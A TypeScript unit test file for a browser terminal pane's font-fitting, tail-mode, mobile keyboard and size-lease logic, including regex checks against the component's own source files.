test("fitStep: the cap belongs to one stage size and is dropped when the stage changes", () => {
  const base = { cw: 8.4, ch: 17, cur: 14, rows: 30, usedCols: 100, min: 8, max: 22 };
  const a = fitStep({ ...base, stage: { w: 800, h: 500 } }); // 14 overflows: 100 * 8.4 = 840 > 800
  assert.ok(a.cap !== undefined && a.cap.font === 13 && a.want <= 13);
  const same = fitStep({ ...base, stage: { w: 800, h: 500 }, cap: a.cap });
  assert.ok(same.want <= 13);
  const bigger = fitStep({ ...base, cur: 13, cw: 7.8, ch: 16, stage: { w: 1400, h: 900 }, cap: a.cap });
  assert.equal(bigger.cap, undefined);
  assert.ok(bigger.want > 13);
});

test("holdTitle: the reserved title height only grows while the stage stays the same (a font-dependent wrap cannot flip the fit)", () => {
  let t = holdTitle(undefined, "a", 26);
  t = holdTitle(t, "a", 46); // wrapped at the bigger font
  t = holdTitle(t, "a", 26); // unwrapped at the smaller one: the reservation stays
  assert.equal(t.h, 46);
  assert.equal(holdTitle(t, "b", 26).h, 26); // another stage size or mode starts over
  // the loop seen in the browser: at a bigger font the bar wraps (46), at a smaller one it does not (26)
  const run = (hold: boolean, stageH: number) => {
    let cur = 14, held: { key: string; h: number } | undefined, cap: ReturnType<typeof fitStep>["cap"];
    const seq: number[] = [];
    for (let i = 0; i < 12; i++) {
      const titleH = cur >= 15 ? 46 : 26;
      held = hold ? holdTitle(held, "s", titleH) : { key: "s", h: titleH };
      const r = fitStep({ stage: { w: 837, h: stageH - held.h }, cw: cur * 0.6, ch: Math.ceil(cur * 1.17), cur, rows: 40, usedCols: 80, cap: hold ? cap : undefined, min: 8, max: 22 });
      cap = r.cap; cur = r.want; seq.push(cur);
    }
    return new Set(seq.slice(-4)).size;
  };
  let flips = 0;
  for (let h = 650; h <= 800; h++) {
    if (run(false, h) > 1) flips++;
    assert.equal(run(true, h), 1, `stage ${h}`);
  }
  assert.ok(flips > 0, "without the hold the model flips (the browser's 14 <-> 15), otherwise this test proves nothing");
});

test("bufferCols reuses one scratch cell (a refit must not allocate a cell per probe) and returns the same result", () => {
  const rows = ["abc", "", "héllo wörld   "];
  let allocated = 0;
  const mk = (ch: string) => { allocated++; return { getChars: () => ch, getWidth: () => 1 }; };
  const scratch = { ch: "", getChars() { return this.ch; }, getWidth: () => 1 };
  const seen = new Set<unknown>();
  const buf = {
    viewportY: 0,
    getNullCell: () => scratch,
    getLine: (y: number) => (y < rows.length ? {
      getCell: (x: number, cell?: typeof scratch) => {
        const c = rows[y][x] ?? "";
        if (cell === undefined) return mk(c);
        seen.add(cell);
        cell.ch = c;
        return cell;
      },
    } : undefined),
  };
  assert.equal(bufferCols(buf, 3, 200), 11); // "héllo wörld" = 11 cells, trailing spaces do not count
  assert.equal(allocated, 0, "no per-probe allocation when a scratch cell can be used");
  assert.deepEqual([...seen], [scratch], "every probe used the one scratch cell");
  // a buffer without getNullCell still works (allocating)
  assert.equal(bufferCols({ viewportY: 0, getLine: (y) => (y === 0 ? { getCell: (x: number) => mk("abc"[x] ?? "") } : undefined) }, 1, 20), 3);
});

// xterm rounds cell sizes to whole pixels (measured: 5x9 at 8px); this model rounds like that, so the fit has to find the real largest font
const xtermCell = (f: number) => ({ cw: Math.round(0.6 * f), ch: Math.ceil(1.1 * f) });

/** Runs the cell fit to rest the way PaneTerminal does (measure at the current font, decide, apply; no hysteresis, no sharing). */
function settleCell(body: { w: number; h: number }, cols: number, rows: number, titleH = 26, start = 14): number[] {
  const stage = stageOf(body, titleH, CELL_STAGE_MARGIN);
  const seq = [start];
  let cap: ReturnType<typeof fitStep>["cap"];
  for (let i = 0; i < 12; i++) {
    const cur = seq[seq.length - 1];
    const { cw, ch } = xtermCell(cur);
    const r = fitStep({ stage, cw, ch, cur, rows, usedCols: cols, cap, min: 8, max: 18, probe: true });
    cap = r.cap;
    seq.push(nextFont("cell", cur, r.want, true));
  }
  return seq;
}
const rest = (seq: number[]) => { assert.equal(new Set(seq.slice(-4)).size, 1, seq.join(",")); return seq[seq.length - 1]; };

test("a grid cell of 744x292 with a 107-col, 23-row pane gets a font of at least 10 (the user's 8px floor bug)", () => {
  assert.ok(rest(settleCell({ w: 744, h: 292 }, 107, 23)) >= 10);
  assert.ok(rest(settleCell({ w: 744, h: 292 }, 107, 23, 26, 8)) >= 10, "growing from the 8px the page used to get stuck at");
});

test("a cell fit rests at an exact fit (no flip) and the frame fills the limiting dimension", () => {
  const f = rest(settleCell({ w: 744, h: 292 }, 107, 23));
  const { cw, ch } = xtermCell(f);
  const stage = stageOf({ w: 744, h: 292 }, 26, CELL_STAGE_MARGIN);
  assert.ok(107 * cw <= stage.w && 23 * ch <= stage.h, "it fits");
  assert.ok(23 * ch / stage.h > 0.95 || 107 * cw / stage.w > 0.95, "and one dimension is filled");
  const next = xtermCell(f + 1);
  assert.ok(107 * next.cw > stage.w || 23 * next.ch > stage.h, "one font more would not fit: it is the largest");
  // a body sized exactly to the frame of some font keeps that font
  for (const exact of [9, 11, 13]) {
    const c = xtermCell(exact);
    const body = { w: 100 * c.cw + CELL_STAGE_MARGIN + 2, h: 30 * c.ch + 26 + CELL_STAGE_MARGIN + 2 };
    assert.equal(rest(settleCell(body, 100, 30)), exact, `exact fit at ${exact}`);
  }
});

test("a wider pty picks a smaller font, never below 8; independent cells get their own font", () => {
  const body = { w: 744, h: 292 };
  const narrow = rest(settleCell(body, 107, 23));
  const wider = rest(settleCell(body, 130, 23));
  const huge = rest(settleCell(body, 320, 23));
  assert.ok(wider < narrow, `${wider} < ${narrow}`);
  assert.equal(huge, 8); // never below the floor (the cell then crops, as documented)
});

test("two cells side by side settle independently from different used widths (no shared minimum)", () => {
  const body = { w: 744, h: 292 };
  const a = settleCell(body, 107, 23);
  const b = settleCell(body, 130, 23);
  const stage = stageOf(body, 26, CELL_STAGE_MARGIN);
  for (const [seq, cols] of [[a, 107], [b, 130]] as const) {
    const f = rest(seq);
    const c = xtermCell(f);
    assert.ok(cols * c.cw <= stage.w && 23 * c.ch <= stage.h, `${cols} cols fit at ${f}`);
    const up = xtermCell(f + 1);
    assert.ok(cols * up.cw > stage.w || 23 * up.ch > stage.h, `${f + 1} would not fit for ${cols} cols`);
  }
  assert.ok(rest(a) > rest(b), "the wider pane has the smaller font, the narrow one is not dragged down");
});

test("cells apply every change of the fit at once; single and zoom keep the content-driven hysteresis", () => {
  assert.equal(nextFont("cell", 8, 9, true), 9);
  assert.equal(nextFont("cell", 9, 8, true), 8);
  assert.equal(nextFont("zoom", 8, 9, true), 8);
  assert.equal(nextFont("single", 8, 9, true), 8);
  assert.equal(nextFont("zoom", 8, 9, false), 9); // a resize-driven fit stays exact
  assert.equal(nextFont("zoom", 9, 8, true), 8);
});

test("the cell stage margin is small (8px) and the single/zoom margin is unchanged (12px)", () => {
  assert.equal(CELL_STAGE_MARGIN, 8);
  assert.equal(STAGE_MARGIN, 12);
  assert.deepEqual(stageOf({ w: 744, h: 292 }, 26, 8), { w: 734, h: 256 });
});

test("fitStep: single and zoom do not probe (their look is unchanged); only a cell tries one font up", () => {
  const base = { stage: { w: 500, h: 300 }, cw: 5, ch: 9, cur: 8, rows: 30, usedCols: 100, min: 8, max: 22 };
  assert.equal(fitStep(base).want, 8); // exact fit at 8 by the measure: stays
  assert.equal(fitStep({ ...base, probe: true }).want, 9); // a cell probes 9
  // a real overshoot: at 9 the cells measure 5x10, 30 rows need 300 px but the stage holds 280
  const over = fitStep({ ...base, stage: { w: 500, h: 280 }, cur: 9, cw: 5, ch: 10, probe: true });
  assert.equal(over.want, 8);
  assert.deepEqual(over.cap?.font, 8);
});

test("fitStep: the cap survives a growing used width (a TUI streaming wider lines causes no 1px flash per step) but not a bigger stage", () => {
  const stage = { w: 734, h: 256 };
  let cap: ReturnType<typeof fitStep>["cap"];
  let cur = 14;
  for (let i = 0; i < 12; i++) { // settle at 100 cols x 23 rows
    const c = xtermCell(cur);
    const r = fitStep({ stage, cw: c.cw, ch: c.ch, cur, rows: 23, usedCols: 100, cap, min: 8, max: 18, probe: true });
    cap = r.cap; cur = r.want;
  }
  const rested = cur;
  assert.ok(cap !== undefined && cap.font === rested);
  for (const cols of [101, 105, 110, 115]) { // wider content that still fits: the font does not move, not even for one frame
    const c = xtermCell(rested);
    if (cols * c.cw > stage.w) break;
    const r = fitStep({ stage, cw: c.cw, ch: c.ch, cur: rested, rows: 23, usedCols: cols, cap, min: 8, max: 18, probe: true });
    assert.equal(r.want, rested, `${cols} cols`);
    assert.deepEqual(r.cap, cap);
  }
  const c = xtermCell(rested);
  const bigger = fitStep({ stage: { w: 1400, h: 600 }, cw: c.cw, ch: c.ch, cur: rested, rows: 23, usedCols: 100, cap, min: 8, max: 18, probe: true });
  assert.ok(bigger.want > rested, "a bigger stage drops the cap and grows");
});

/** Tail mode as PaneTerminal runs it: fitStep gets rows' = tailRows(rows); vis/cut follow from the settled font. */
function settleTail(body: { w: number; h: number }, cols: number, rows: number, tail = true, titleH = 26, start = 14) {
  const stage = stageOf(body, titleH, CELL_STAGE_MARGIN);
  const seq = [start];
  let cap: ReturnType<typeof fitStep>["cap"];
  for (let i = 0; i < 12; i++) {
    const cur = seq[seq.length - 1];
    const { cw, ch } = xtermCell(cur);
    const r = fitStep({ stage, cw, ch, cur, rows: tail ? tailRows(rows) : rows, usedCols: cols, cap, min: 8, max: 18, probe: true });
    cap = r.cap;
    seq.push(nextFont("cell", cur, r.want, true));
  }
  const font = rest(seq);
  const vis = tail ? visibleRows(stage.h, xtermCell(font).ch, rows) : rows;
  return { seq, font, vis, cut: rows - vis, stage };
}

test("tailRows keeps 75 % of the rows (rounded up, at least 1); visibleRows is what the stage holds (1..rows)", () => {
  assert.equal(TAIL_FRACTION, 0.75);
  assert.equal(tailRows(23), 18);
  assert.equal(tailRows(3), 3);
  assert.equal(tailRows(0), 1);
  assert.equal(visibleRows(258, 12, 23), 21);
  assert.equal(visibleRows(258, 14, 23), 18);
  assert.equal(visibleRows(100, 20, 3), 3);
  assert.equal(visibleRows(5, 20, 23), 1);
  assert.equal(visibleRows(255.8, 14.22, 23), 18, "fitStep's 0.5 px tolerance: 18 rows (255.96) are accepted, so 18 are visible");
});

test("cursorHidden: only when rows are cut and the cursor row lies inside them", () => {
  assert.equal(cursorHidden(2, 4), true);
  assert.equal(cursorHidden(4, 4), false);
  assert.equal(cursorHidden(0, 0), false);
});

test("tail fit: a 744x292 cell with 103 cols x 23 rows gets font >= 11 with >= 18 rows visible, and rests", () => {
  const t = settleTail({ w: 744, h: 292 }, 103, 23);
  assert.ok(t.font >= 11, `font ${t.font}`);
  assert.ok(t.vis >= 18, `vis ${t.vis}`);
  assert.ok(t.cut <= Math.floor(0.25 * 23), `cut ${t.cut} of 23`); // 5
  // two more rounds from the rested font return the same font
  const again = settleTail({ w: 744, h: 292 }, 103, 23, true, 26, t.font);
  assert.equal(again.font, t.font);
  const whole = settleTail({ w: 744, h: 292 }, 103, 23, false);
  // note: this compares two runs of the same fit code (a smoke check); real whole-mode coverage is the e2e
  assert.deepEqual(whole.font, rest(settleCell({ w: 744, h: 292 }, 103, 23)), "whole mode keeps today's result");
  assert.ok(whole.font < t.font, "tail is bigger than whole");
  assert.equal(whole.cut, 0);
});

test("tail fit: a 150-column pane is limited by its width (0 cut); a 60-column pane counts as 80 columns", () => {
  const wide = settleTail({ w: 920, h: 292 }, 150, 23); // stage 910 px: 150 cols fit at 10 px, 11 px overflows
  const c = xtermCell(wide.font);
  assert.ok(150 * c.cw <= wide.stage.w && 150 * xtermCell(wide.font + 1).cw > wide.stage.w, "width-limited font");
  assert.equal(wide.cut, 0);
  const narrow = settleTail({ w: 744, h: 292 }, 60, 23);
  const same80 = settleTail({ w: 744, h: 292 }, 80, 23);
  assert.equal(narrow.font, same80.font, "60 columns count as 80");
  assert.ok(narrow.cut <= Math.floor(0.25 * 23), `cut ${narrow.cut}`);
});

test("tail fit: at the 8px floor with 60 rows the cut is above 25 % and the bottom stays", () => {
  const t = settleTail({ w: 744, h: 292 }, 107, 60);
  assert.equal(t.font, 8);
  assert.equal(t.cut, 60 - visibleRows(t.stage.h, xtermCell(8).ch, 60));
  assert.ok(t.cut > 0.25 * 60, `cut ${t.cut}`);
  assert.ok(t.vis >= 1);
});

test("tail fit: cells with different used widths settle at different fonts; an exact fit at 9, 11, 13 does not flip", () => {
  const body = { w: 744, h: 292 };
  assert.ok(settleTail(body, 107, 23).font > settleTail(body, 130, 23).font);
  for (const exact of [9, 11, 13]) {
    const c = xtermCell(exact);
    const rows = 30, tr = tailRows(rows);
    const b = { w: 100 * c.cw + CELL_STAGE_MARGIN + 2, h: tr * c.ch + 26 + CELL_STAGE_MARGIN + 2 };
    assert.equal(settleTail(b, 100, rows).font, exact, `exact fit at ${exact}`);
  }
});

test("cursorViewRow: the cursor's row in the VIEWPORT (cursorY counts from baseY); out of range = undefined (not hidden)", () => {
  assert.equal(cursorViewRow({ baseY: 0, cursorY: 5, viewportY: 0 }, 23), 5);
  assert.equal(cursorViewRow({ baseY: 100, cursorY: 22, viewportY: 100 }, 23), 22, "at the bottom of the scrollback");
  assert.equal(cursorViewRow({ baseY: 100, cursorY: 22, viewportY: 98 }, 23), undefined, "scrolled up two rows: the cursor is below the viewport");
  assert.equal(cursorViewRow({ baseY: 100, cursorY: 3, viewportY: 98 }, 23), 5, "scrolled up: the cursor sits two rows lower in the view");
  assert.equal(cursorViewRow({ baseY: 100, cursorY: 0, viewportY: 102 }, 23), undefined, "scrolled past the cursor (above the view)");
});

test("parseFill: fill mode is on unless ?fill=off; the font defaults to 14 and is limited to 8..18", () => {
  assert.deepEqual(parseFill(""), { on: true, font: 14, singleFont: 14, singleFontSet: false });
  assert.deepEqual(parseFill("?fill=pty"), { on: true, font: 14, singleFont: 14, singleFontSet: false });
  assert.deepEqual(parseFill("?fill=off"), { on: false, font: 14, singleFont: 14, singleFontSet: false });
  assert.deepEqual(parseFill("?fill=pty&fillfont=12"), { on: true, font: 12, singleFont: 14, singleFontSet: false });
  assert.equal(parseFill("?fill=pty&fillfont=5").font, 14);
  assert.equal(parseFill("?fill=pty&fillfont=40").font, 14);
  assert.equal(parseFill("?fillfont=abc").font, 14);
});

test("fill size: a 734x256 stage at 12 px (cell 7.2 x 14) holds 101x18 cells, clamped to 2..500", () => {
  assert.deepEqual(dimsAtFont(12, { cols: Math.floor(734 / 7.2), rows: Math.floor(256 / 14) }, 12), { cols: 101, rows: 18 });
  assert.deepEqual(dimsAtFont(12, { cols: 0, rows: 9999 }, 12), { cols: 2, rows: 500 });
});

test("single fill font: 14 px by default, ?singlefont=8..18 overrides; cells keep fillfont (14); the single stage holds floor(stage/cell) cells", () => {
  assert.deepEqual(parseFill("").singleFont, 14);
  assert.equal(parseFill("?singlefont=13").singleFont, 13);
  assert.equal(parseFill("?singlefont=7").singleFont, 14);
  assert.equal(parseFill("?singlefont=19").singleFont, 14);
  const f = parseFill("?singlefont=13&fillfont=11");
  assert.equal(fillFont("single", f), 13);
  assert.equal(fillFont("cell", f), 11);
  // a 1497x593 body: stage 1497-12-2 x 593-12-2-26 = 1483x553; at 14 px a cell is 8x16 (xterm rounds)
  assert.deepEqual(dimsAtFont(14, { cols: Math.floor(1483 / 8), rows: Math.floor(553 / 16) }, 14), { cols: 185, rows: 34 });
});

test("fillRetryDelay: 2, 4, 8, 16, 30 s (cap) while refused or lost quickly; a lease held for 10 s or more starts over at 1 s", () => {
  assert.equal(fillRetryDelay(undefined, undefined), 2000);
  assert.equal(fillRetryDelay(2000, undefined), 4000);
  assert.equal(fillRetryDelay(16_000, undefined), 30_000);
  assert.equal(fillRetryDelay(30_000, undefined), 30_000);
  assert.equal(fillRetryDelay(8000, 12_000), 1000, "held long enough: the loss is a new event");
  assert.equal(fillRetryDelay(8000, 3000), 16_000, "a take -> lose loop keeps growing its delay");
  assert.equal(fillRetryDelay(undefined, 3000), 2000);
});

test("fillAskEnded: a failed background fill ask always clears fillAsk and never shows a notice; it only retries while the view is still fill-active", () => {
  assert.deepEqual(fillAskEnded(true, true), { clearAsk: true, retry: true, notice: false });
  assert.deepEqual(fillAskEnded(true, false), { clearAsk: true, retry: false, notice: false }, "zoomed/off screen meanwhile: asks again when it is fill-active again");
  assert.deepEqual(fillAskEnded(false, true), { clearAsk: false, retry: false, notice: true }, "the user's own click keeps its notice");
  assert.deepEqual(fillAskEnded(false, false), { clearAsk: false, retry: false, notice: true });
});

// ---- text size: the fixed terminal font of the single and zoom views ----
test("parseFill: singleFontSet is true whenever ?singlefont is present, even with an invalid value (which keeps the default 14, but the option still counts as set: the URL wins over the setting)", () => {
  assert.equal(parseFill("").singleFontSet, false);
  assert.deepEqual([parseFill("?singlefont=16").singleFont, parseFill("?singlefont=16").singleFontSet], [16, true]);
  assert.deepEqual([parseFill("?singlefont=99").singleFont, parseFill("?singlefont=99").singleFontSet], [14, true]);
  assert.equal(parseFill("?singlefont=").singleFontSet, true);
  assert.equal(parseFill("?fillfont=12").singleFontSet, false);
});

test("terminalFont: a fixed size only for single and zoom; Auto, cells and the URL keep today's rule (undefined)", () => {
  assert.equal(terminalFont("cell", 16, false), undefined);
  assert.equal(terminalFont("single", undefined, false), undefined);
  assert.equal(terminalFont("single", 16, false), 16);
  assert.equal(terminalFont("zoom", 12, false), 12);
  assert.equal(terminalFont("single", 16, true), undefined, "?singlefont wins");
  assert.equal(terminalFont("zoom", 16, true), undefined);
});

test("fillFontFor: fill mode keeps the real pane at 80 columns or more; without a choice, for cells and with ?singlefont it is exactly fillFont", () => {
  const f = { font: 13, singleFont: 14, singleFontSet: false };
  const cell = (k: number) => (font: number) => font * k;
  const cols = (w: number, font: number, k: number) => Math.floor(w / (font * k));
  // a roomy stage: the chosen font as is
  assert.equal(fillFontFor("single", f, 16, { width: 1400 }, cell(0.6)), 16);
  // a narrow stage: the largest font that keeps 80 columns
  const w = 700;
  const expected = [18, 17, 16, 15, 14, 13, 12, 11, 10, 9, 8].find((x) => cols(w, x, 0.6) >= 80)!;
  assert.equal(fillFontFor("single", f, 18, { width: w }, cell(0.6)), expected);
  assert.ok(expected < 18 && cols(w, expected, 0.6) >= 80 && cols(w, expected + 1, 0.6) < 80, "it is the LARGEST font with 80 columns");
  assert.equal(fillFontFor("single", f, 18, { width: 10 }, cell(0.6)), MIN_FONT, "never below MIN_FONT");
  // no choice / cells / the URL: exactly fillFont
  assert.equal(fillFontFor("single", f, undefined, { width: 300 }, cell(0.6)), fillFont("single", f));
  assert.equal(fillFontFor("cell", f, 18, { width: 300 }, cell(0.6)), fillFont("cell", f));
  assert.equal(fillFontFor("single", { ...f, singleFont: 16, singleFontSet: true }, 12, { width: 300 }, cell(0.6)), 16);
  assert.equal(fillFontFor("zoom", f, 18, { width: 700 }, cell(0.6)), fillFontFor("single", f, 18, { width: 700 }, cell(0.6)), "zoom is filled like the single view [lc120]");
});

test("[lc120] fillFontFor on a phone or tablet: the chosen size, Auto = 14 px, the font shrinks only below 32 columns", () => {
  const f = { font: 14, singleFont: 14, singleFontSet: false };
  const cell = (font: number) => font * 0.6;
  for (const v of ["single", "zoom"] as const) {
    assert.equal(fillFontFor(v, f, undefined, { width: 366 }, cell, true), 14, "Auto");
    assert.equal(fillFontFor(v, f, 16, { width: 366 }, cell, true), 16, "38 columns are enough");
    assert.equal(fillFontFor(v, f, 18, { width: 366 }, cell, true), 18, "33 columns are enough");
    assert.equal(fillFontFor(v, f, 18, { width: 300 }, cell, true), 15, "the largest font with 32 columns");
    assert.equal(fillFontFor(v, f, undefined, { width: 200 }, cell, true), 10, "Auto shrinks too");
    assert.equal(fillFontFor(v, f, 12, { width: 10 }, cell, true), MIN_FONT);
  }
  assert.equal(fillFontFor("cell", f, 18, { width: 200 }, cell, true), 14, "a grid cell keeps fillfont");
  assert.equal(fillFontFor("single", { ...f, singleFont: 16, singleFontSet: true }, 12, { width: 200 }, cell, true), 16, "?singlefont wins");
});

test("[lc120] fillRows: a phone keeps its rows while the keyboard is up and never goes below 12; a desktop follows the stage", () => {
  assert.equal(fillRows({ now: 18, small: true, typing: true, tall: 40 }), 40, "keyboard open");
  assert.equal(fillRows({ now: 44, small: true, typing: true, tall: 40 }), 44, "a taller stage is taken at once");
  assert.equal(fillRows({ now: 18, small: true, typing: false, tall: 40 }), 18, "keyboard closed");
  assert.equal(fillRows({ now: 18, small: true, typing: true }), 18, "nothing seen yet");
  assert.equal(fillRows({ now: 7, small: true, typing: false }), 12);
  assert.equal(fillRows({ now: 7, small: false, typing: false, tall: 40 }), 7, "desktop unchanged");
});

test("[lc120] rows while typing follow the tallest stage seen at this width: a turned phone starts over, the keyboard shrinks nothing", () => {
  const rowsOf = (t: { h: number }) => Math.floor(t.h / 18);
  const ask = (t: { h: number }, stage: number) => fillRows({ now: Math.floor(stage / 18), small: true, typing: true, tall: rowsOf(t) });
  // turned during Take control: portrait 45 rows, then sideways
  let t = tallest(undefined, "single 390", 810, true);
  t = tallest(t, "single 844", 306, true);
  assert.equal(ask(t, 306), 17, "the new width follows the new stage");
  // keyboard up and down at the same width: unchanged
  t = tallest(t, "single 844", 100, true);
  assert.equal(ask(t, 100), 17);
  // turned with the keyboard up: what is left of the stage, and one more resize when the keyboard closes
  t = tallest(tallest(undefined, "single 390", 810, true), "single 844", 100, true);
  assert.equal(ask(t, 100), 12);
  assert.equal(ask(tallest(t, "single 844", 306, true), 306), 17);
  // a view that never held the size: the stage was seen before the first tap opened the keyboard
  t = tallest(tallest(undefined, "single 390", 810, false), "single 390", 360, true);
  assert.equal(ask(t, 360), 45);
  // the same width in another view (zoom, then a half-height grid cell) does not inherit
  assert.equal(tallest(tallest(undefined, "single 390", 810, true), "cell 390", 400, true).h, 400);
});

test("[lc120] a layout that got shorter at the same width is the new height: the keyboard brings no old rows back", () => {
  let t = tallest(undefined, "single 390", 810, false);
  t = tallest(t, "single 390", 760, false); // a pane switcher or bigger interface text
  t = tallest(t, "single 390", 400, true); // the keyboard
  assert.equal(fillRows({ now: Math.floor(400 / 18), small: true, typing: true, tall: Math.floor(t.h / 18) }), Math.floor(760 / 18));
});

test("[lc120] followTop: the desk shows the cursor with the rows under it, the end when the cursor is unknown", () => {
  const at = (cursorTop?: number) => followTop({ cursorTop, cursorBottom: cursorTop === undefined ? undefined : cursorTop + 16, view: 300, full: 700 });
  assert.equal(at(40), 0, "a fresh pi at the top of an empty pane");
  assert.equal(at(400), 164, "three rows stay visible under the cursor");
  assert.equal(at(650), 400, "near the end");
  assert.equal(at(undefined), 400, "unknown");
  assert.equal(followTop({ cursorTop: 400, cursorBottom: 416, view: 40, full: 700 }), 400, "a view lower than those rows still shows the cursor");
  assert.equal(followTop({ view: 700, full: 300 }), 0);
});

test("[lc120] followDesk: it follows until the owner scrolls away, and again once they are back", () => {
  assert.deepEqual(followDesk({ at: 0, target: 164, max: 400 }), { stick: true, left: 164, move: 164 }, "a new view");
  assert.deepEqual(followDesk({ at: 164, left: 164, stick: true, target: 200, max: 400 }), { stick: true, left: 200, move: 200 }, "the cursor moved");
  assert.deepEqual(followDesk({ at: 50, left: 164, stick: true, target: 164, max: 400 }), { stick: false, left: 164 }, "the owner scrolled up");
  assert.deepEqual(followDesk({ at: 50, left: 164, stick: false, target: 200, max: 400 }), { stick: false, left: 164 }, "left alone");
  assert.deepEqual(followDesk({ at: 300, left: 0, stick: true, target: 0, max: 400 }), { stick: false, left: 0 }, "scrolled down from the top: not yanked back");
  assert.deepEqual(followDesk({ at: 199, left: 164, stick: false, target: 200, max: 400 }), { stick: true, left: 199 }, "back again");
  assert.deepEqual(followDesk({ at: 100, left: 300, stick: true, target: 60, max: 100 }), { stick: true, left: 60, move: 60 }, "the browser clamped the position: not the owner");
  assert.deepEqual(followDesk({ at: 0, left: 164, stick: false, target: 0, max: 0 }), { stick: true }, "nothing to scroll: forget");
});

test("[lc120] fitAway: a view that lost the size waits without a timer and asks again when the pane is free or its owner uses it", () => {
  assert.deepEqual(fitAway({}, "elsewhere", 1000), { next: { away: "elsewhere" }, ask: false });
  assert.deepEqual(fitAway({}, "busy", 1000), { next: { away: "busy" }, ask: false }, "somebody pressed Take control: no hint, no timer");
  assert.deepEqual(fitAway({ away: "elsewhere" }, "free", 1000), { next: {}, ask: true });
  assert.deepEqual(fitAway({ away: "busy" }, "use", 1000), { next: { askedAt: 1000 }, ask: true });
  assert.deepEqual(fitAway({}, "use", 1000), { next: {}, ask: false }, "a use of a view that is not waiting asks nothing");
});

test("[lc120] fitAway: a use asks at most once per second, also after the answer was elsewhere again", () => {
  const asked = fitAway({ away: "elsewhere" }, "use", 1000).next;
  const refused = fitAway(asked, "elsewhere", 1100).next;
  assert.deepEqual(refused, { away: "elsewhere", askedAt: 1000 });
  assert.deepEqual(fitAway(refused, "use", 1999), { next: refused, ask: false });
  assert.deepEqual(fitAway(refused, "use", 2000), { next: { askedAt: 2000 }, ask: true });
  assert.equal(fitAway(refused, "free", 1200).ask, true, "free is not limited");
});

test("[lc120] source: the fill ask says whether the device is in use, a size lease never shows Controlling, a waiting view has no timer", () => {
  const src = readFileSyncLease(new URL("PaneTerminal.tsx", import.meta.url), "utf8");
  assert.match(src, /send\(\{ t: "term\.control", sid: L\.sid, fill: inUse\(\) \? "use" : "idle" \}\)/);
  assert.match(src, /m\.mode === "control" && \(m\.fill === true \|\| L\.fillAsk\)\) \{[^\n]*\n\s*if \(!L\.fillAsk\) return;/);
  assert.match(src, /m\.t === "term\.fit"/);
  assert.match(src, /if \(m\.state === "elsewhere"\) \{ setHeld\(false\); setNotice\(undefined\);/, "a size lease elsewhere: nobody types there, the busy note and Take over are over");
  assert.match(src, /r\.kind === "busy"\) \{[^\n]*fitDo\("busy"\)/);
  assert.doesNotMatch(src, /r\.kind === "busy"\) \{[^\n]*fillRetry\(/);
  assert.match(src, /L\.fit\?\.away === undefined/);
  assert.match(src, /onUse\(/);
  assert.match(src, /data-testid="fit-elsewhere"[^\n]*\n?[^\n]*Fitted to your other device\. Tap or click to fit it here\./);
  assert.match(readFileSyncLease(new URL("panes.css", import.meta.url), "utf8"), /\.frame-hint\.fit-elsewhere span \{[^}]*background: var\(--term-bg\)/);
});

test("[lc120] source: every device fills; only ?fill=off stops it", () => {
  const read = (f: string) => readFileSyncLease(new URL(f, import.meta.url), "utf8");
  const src = read("PaneTerminal.tsx");
  assert.match(src, /const fillOk = FILL_CONFIG\.on;/);
  assert.doesNotMatch(src, /useDesktopEnv|fillEligible/);
  assert.match(src, /fillFontFor\([^\n]*, small\)/);
  // the STAGE (the header taken off: a taller controlling header must not shrink it), seen on every refit, also while this view does not hold the size
  assert.match(src, /const typing = coarse [^\n]*\n\s*L\.tall = tallest\(L\.tall, `\$\{variantRef\.current\} \$\{stage\.w\}`, stage\.h, typing\);/);
  assert.match(src, /rows: fillRows\(\{ now: [^\n]*tall: Math\.floor\(L\.tall\.h \/ ch\) \}\)/);
  assert.doesNotMatch(src, /sentRows/);
  assert.match(src, /onFit=\{fillActive \? undefined : fitPane\}/);
  assert.match(read("PaneHeader.tsx"), /\{p\.controlling && p\.onFit && <button type="button" onClick=\{p\.onFit\}/);
  const main = read("MainArea.tsx");
  assert.match(main, /const coarse = useMedia\("\(pointer: coarse\)"\);/);
  assert.match(main, /if \(!coarse [^\n]*\) return;\s*return bindVisualHeight\(app, window\.visualViewport\);\s*\}, \[coarse\]\);/);
  assert.match(read("base.css"), /#app \{ height: var\(--vvh, 100dvh\); position: relative; top: var\(--vvt, 0\);/);
});

test("termTitleKey differs per interface scale, stage, variant, fill/mode (the reserved header height must shrink again when the scale does)", () => {
  const base = { stageW: 390, stageH: 700, variant: "single" as const, fill: false, cols: 80, mode: "observe" as const, tail: false, scale: 1 };
  const k = termTitleKey(base);
  assert.notEqual(k, termTitleKey({ ...base, scale: 1.3 }));
  assert.notEqual(k, termTitleKey({ ...base, stageW: 391 }));
  assert.notEqual(k, termTitleKey({ ...base, variant: "zoom" }));
  assert.notEqual(k, termTitleKey({ ...base, mode: "control" }));
  assert.notEqual(termTitleKey({ ...base, fill: true }), termTitleKey({ ...base, fill: true, cols: 120 }));
  assert.equal(termTitleKey({ ...base, fill: true, mode: "control" }), termTitleKey({ ...base, fill: true, mode: "observe" }), "fill: no mode in the key (taking control must not resize the pane)");
  assert.equal(k, termTitleKey({ ...base }));
});

test("PaneTerminal reads the chosen size AT CALL TIME and subscribes to both text signals (refit is a closure built once per terminal)", async () => {
  const { readFileSync } = await import("node:fs");
  const src = readFileSync(new URL("PaneTerminal.tsx", import.meta.url), "utf8");
  assert.match(src, /termFont\(termText\.get\(\)\)/, "read through get() at call time");
  assert.doesNotMatch(src, /const \w+ = termFont\(termText\.get\(\)\);\s*useEffect/, "never captured outside the effect's closure");
  assert.match(src, /termText\.subscribe\(settle\)/);
  assert.match(src, /uiText\.subscribe\(settle\)/);
  assert.match(src, /textSub\(\);\s*uiSub\(\);/, "both unsubscribed in the cleanup");
  assert.match(src, /termTitleKey\(\{[^}]*scale: uiScale\(uiText\.get\(\)\)/, "the title key carries the interface scale");
  assert.match(src, /fillFontFor\(/);
  assert.match(src, /dimsAtFont\(avail\.font, avail, /, "Fit pane passes the chosen font as its target");
});

// --- a new lease while the fill lease is held: re-fit ONLY when no fit was ever sent ---
import { readFileSync as readFileSyncLease } from "node:fs";
import { leaseChanged, refitOnNewLease } from "./term.ts";

test("leaseChanged: a different defined lease is a change; the SAME lease twice is not (no resize storm); no lease is never a change", () => {
  assert.equal(leaseChanged(1, 2), true);
  assert.equal(leaseChanged(undefined, 1), true);
  assert.equal(leaseChanged(2, 2), false, "GUARD: the same lease twice");
  assert.equal(leaseChanged(2, undefined), false);
  assert.equal(leaseChanged(undefined, undefined), false);
});

